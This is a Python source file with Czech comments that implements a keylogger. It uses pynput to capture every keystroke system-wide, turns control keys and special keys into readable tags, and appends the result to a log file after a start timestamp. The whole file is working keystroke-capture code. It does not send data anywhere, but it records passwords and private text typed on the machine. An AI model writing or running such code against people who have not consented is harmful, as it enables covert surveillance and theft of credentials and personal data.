from pynput.keyboard import Listener, Key, KeyCode
import constant
from datetime import datetime

# ciste modifikatory - do logu je nepiseme, jen meni nasledujici znak
MODIFIERS = {
    Key.shift, Key.shift_l, Key.shift_r,
    Key.ctrl, Key.ctrl_l, Key.ctrl_r,
    Key.alt, Key.alt_l, Key.alt_r, Key.alt_gr,
    Key.cmd, Key.cmd_l, Key.cmd_r,
}


def format_key(key):
    """Prevede stisknutou klavesu na citelny text do logu."""
    # bezny znak (pismeno, cislice, symbol)
    if isinstance(key, KeyCode) and key.char is not None:
        ch = key.char
        if ch.isprintable():
            return ch
        if ch in ('\n', '\r'):
            return '\n'
        if ch == '\t':
            return '\t'
        # netisknutelny control znak, napr. Ctrl+C -> '\x03'
        code = ord(ch)
        if 1 <= code <= 26:
            return f'[ctrl+{chr(code + 96)}]'
        return ''  # jiny ridici znak zahodime

    # ciste modifikatory nezapisujeme
    if key in MODIFIERS:
        return ''

    # viditelne mezery / zalomeni radku
    if key == Key.space:
        return ' '
    if key == Key.enter:
        return '\n'
    if key == Key.tab:
        return '\t'

    # ostatni specialni klavesy (backspace, delete, sipky, F1...) -> [nazev]
    return f'[{str(key).replace("Key.", "")}]'


def save_keyboard_clicks_in_file(key):
    text = format_key(key)
    if text:
        with open(constant.txt_file_path, 'a') as f:
            f.write(text)


def save_keyboard_clicks():
    # na zacatek zapiseme casovou znacku, kdy zaznam zacal
    with open(constant.txt_file_path, 'a') as f:
        f.write(f'\n [ zacatek zaznamu: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")} ] \n')

    with Listener(on_press=save_keyboard_clicks_in_file) as ch:
        ch.join()


if __name__ == "__main__":
    save_keyboard_clicks()
